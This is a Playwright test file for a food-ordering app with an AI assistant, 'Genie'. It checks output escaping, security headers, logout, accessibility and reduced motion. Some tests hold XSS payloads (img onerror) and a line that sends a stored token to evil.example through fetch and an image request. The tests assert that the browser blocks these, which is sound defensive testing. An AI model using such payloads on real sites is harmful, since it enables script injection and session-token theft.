import { API, confirmButton, expect, openGenie, say, test } from "./helpers";

test("text from Genie is never HTML, a link or an image", async ({ page, request }) => {
  await openGenie(page, request);
  await say(page, "Write some html");
  const text = '<img src=x onerror="alert(1)"> [link](https://evil.example) **bold**';
  await expect(page.getByText(text, { exact: true }).first()).toBeVisible();
  await expect(page.locator('img[src="x"], a[href*="evil"]')).toHaveCount(0);
});

test("the page policy stops inline scripts and other servers", async ({ page }) => {
  const answer = await page.goto("/");
  const headers = answer!.headers();
  const policy = headers["content-security-policy"];
  expect(policy).toContain(`connect-src 'self' ${API}`);
  expect(policy).toContain("frame-ancestors 'none'");
  expect(policy).not.toMatch(/script-src[^;]*'unsafe-inline'/);
  expect(headers["x-content-type-options"]).toBe("nosniff");
});

test("an injected script does not run, and the token cannot be sent to another server", async ({ context }) => {
  const page = await context.newPage(); // Not the watched page: the browser reports each block.
  await page.goto("/");
  const attack = await page.evaluate(async () => {
    localStorage.setItem("genie-token", "secret");
    document.body.insertAdjacentHTML("beforeend", '<img src="data:," onerror="window.hacked = 1">');
    const blocked: string[] = [];
    document.addEventListener("securitypolicyviolation", (event) => blocked.push(event.effectiveDirective));
    const steal = `https://evil.example/?t=${localStorage.getItem("genie-token")}`;
    const sent = await fetch(steal, { mode: "no-cors" }).then(() => true, () => false);
    new Image().src = steal;
    await new Promise((resolve) => setTimeout(resolve, 500));
    return { ran: "hacked" in window, sent, blocked };
  });
  expect(attack.ran).toBe(false);
  expect(attack.sent).toBe(false);
  expect(attack.blocked).toEqual(expect.arrayContaining(["script-src-attr", "connect-src", "img-src"]));
});

test("the demo gives every visitor an own fresh user", async ({ page }) => {
  const tokens = [];
  for (let visit = 0; visit < 2; visit++) {
    await page.goto("/");
    await page.evaluate(() => localStorage.clear());
    await page.reload();
    await page.getByRole("button", { name: "Try the demo" }).click();
    await expect(page.getByRole("heading", { name: "What do you feel like?" })).toBeVisible();
    await expect(page.getByRole("link", { name: "Veg, Bengaluru" })).toBeVisible();
    tokens.push(await page.evaluate(() => localStorage.getItem("genie-token")));
  }
  expect(tokens[0]).toBeTruthy();
  expect(tokens[0]).not.toBe(tokens[1]);
});

test("log out leaves nothing behind, and Genie needs a login", async ({ page, request }) => {
  await openGenie(page, request);
  await page.goto("/profile");
  await page.getByRole("button", { name: "Log out" }).click();
  await expect.poll(() => page.evaluate(() => localStorage.length)).toBe(0);
  await page.goto("/genie");
  await expect(page).toHaveURL(/\/login/);
});

test("an order works with the keyboard only", async ({ page, request }) => {
  await openGenie(page, request);
  await page.getByLabel("Message to Genie").focus();
  await page.keyboard.type("One masala dosa, please");
  await page.keyboard.press("Enter");
  await expect(confirmButton(page)).toBeEnabled();
  await confirmButton(page).focus();
  await page.keyboard.press("Enter");
  await expect(page.getByRole("heading", { name: "Placed" })).toBeVisible();
});

test("nothing moves for a user who asked for less motion", async ({ page }) => {
  await page.emulateMedia({ reducedMotion: "reduce" });
  await page.goto("/");
  const moving = () =>
    page.evaluate(() => document.getAnimations().filter((a) => a.playState === "running").length);
  await expect.poll(moving).toBe(0);
});
